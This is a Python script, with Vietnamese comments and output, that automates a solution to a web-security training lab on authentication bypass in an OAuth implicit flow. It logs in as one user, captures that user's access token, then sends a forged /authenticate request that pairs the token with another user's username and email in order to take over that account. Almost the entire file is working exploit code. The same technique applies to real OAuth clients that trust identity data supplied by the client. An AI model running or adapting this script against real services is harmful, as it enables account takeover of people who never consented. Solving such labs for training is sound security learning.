# python oauth2_solution_1.py -t https://0ab3005403c590528000bdbb006f007f.web-security-academy.net/ -u wiener -p peter --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import urllib.parse


class OAuth2Exploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password

        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def my_account(self, follow_redirects=False):
        my_account_url = f"{self.url}/my-account"
        response = self.session.get(url=my_account_url, follow_redirects=follow_redirects)
        return response

    def send_request_get(self, url, headers=None, follow_redirects=False):
        response = self.session.get(url=url, headers=headers, follow_redirects=follow_redirects)
        return response

    def send_request_post(self, url, data=None, headers=None, follow_redirects=False):
        response = self.session.post(url=url, data=data, headers=headers, follow_redirects=follow_redirects)
        return response


def main():
    parser = argparse.ArgumentParser(description="Lab: Authentication bypass via OAuth implicit flow")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = OAuth2Exploit(args.target, args.username, args.password, args.proxy)

    # Step 1
    print("[*] Step 1: Lấy URL authorization từ trang /my-account")
    response = exploit_bot.my_account(follow_redirects=True)
    url_step_1 = re.findall(r"(?<=\<meta\shttp\-equiv\=refresh\scontent=\'3\;url\=).*?(?=\'>)", response.text)
    print(f"[+] URL authorization: {urllib.parse.unquote_plus(url_step_1[0])}")

    oauth_domain = re.findall(r"(?<=https:\/\/).*?(?=\/)", urllib.parse.unquote_plus(url_step_1[0]))
    oauth_url = f"https://{oauth_domain[0]}"
    print(f"[+] OAuth domain: {oauth_domain[0]}")

    # Step 2
    print("[*] Step 2: Theo dõi URL authorization để lấy form đăng nhập")
    response_step_1 = exploit_bot.send_request_get(url=url_step_1[0], follow_redirects=True)
    endpoint_step_2_login = re.findall(r"(?<=action=\").*?(?=\")", response_step_1.text)
    url_step_2_login = oauth_url + endpoint_step_2_login[0]
    print(f"[+] Endpoint đăng nhập: {url_step_2_login}")

    # Step 3
    print("[*] Step 3: Gửi thông tin đăng nhập")
    data_step_2_login = {
        "username": exploit_bot.username,
        "password": exploit_bot.password
    }
    response_step_2 = exploit_bot.send_request_post(url=url_step_2_login, data=data_step_2_login, follow_redirects=True)
    endpoint_step_3_confirm_permission = re.findall(r"(?<=action=\").*?(?=\")", response_step_2.text)
    url_step_3_confirm_permission = oauth_url + endpoint_step_3_confirm_permission[0]
    print(f"[+] Endpoint xác nhận quyền: {url_step_3_confirm_permission}")

    # Step 4
    print("[*] Step 4: Xác nhận cấp quyền")
    response_step_3 = exploit_bot.send_request_post(url=url_step_3_confirm_permission, follow_redirects=False)
    location = response_step_3.headers.get("Location")
    print(f"[+] Location header: {location}")

    # Step 5
    print("[*] Step 5: Theo dõi redirect để lấy access_token")
    response_step_4 = exploit_bot.send_request_get(url=location, follow_redirects=False)
    access_token = re.findall(r"(?<=access_token=).*?(?=\&)", response_step_4.text)
    print(f"[+] Access token: {access_token[0]}")

    url_step_5 = re.findall(r"(?<=to\s).*(?=\.)", response_step_4.text)
    response_step_5 = exploit_bot.send_request_get(url=url_step_5[0], follow_redirects=False)
    location = response_step_5.headers.get("Location")
    print(f"[+] Location header (sau khi lấy token): {location}")

    # Step 6
    print("[*] Step 6: Lấy thông tin user từ OAuth server /me")
    me_url = f"https://{oauth_domain[0]}/me"
    headers_me = {"Authorization": f"Bearer {access_token[0]}"}
    response_me = exploit_bot.send_request_get(url=me_url, headers=headers_me, follow_redirects=False)
    print(f"[+] /me response: {response_me.text}")

    # Step 7
    print("[*] Step 7: Khai thác - Gửi POST /authenticate bị sửa đổi")
    authenticate_url = f"{exploit_bot.url}/authenticate"
    tampered_payload = {
        "email": "carlos@carlos-montoya.net",
        "username": "carlos",
        "token": access_token[0]
    }
    headers = {
        "Content-Type": "application/json",
        "Accept": "application/json"
    }
    
    exploit_bot.session.post(
        url=authenticate_url,
        json=tampered_payload,
        headers=headers,
        follow_redirects=False
    )

    print("[*] Step 8: Kiểm tra đăng nhập với tài khoản carlos")
    response_check = exploit_bot.my_account(follow_redirects=True)
    
    # Kiểm tra email của carlos trong response
    if "carlos@carlos-montoya.net" in response_check.text:
        print(f"[*] Solved lab!")
    else:
        print("[-] Exploit chưa thành công, kiểm tra lại.")


if __name__ == "__main__":
    main()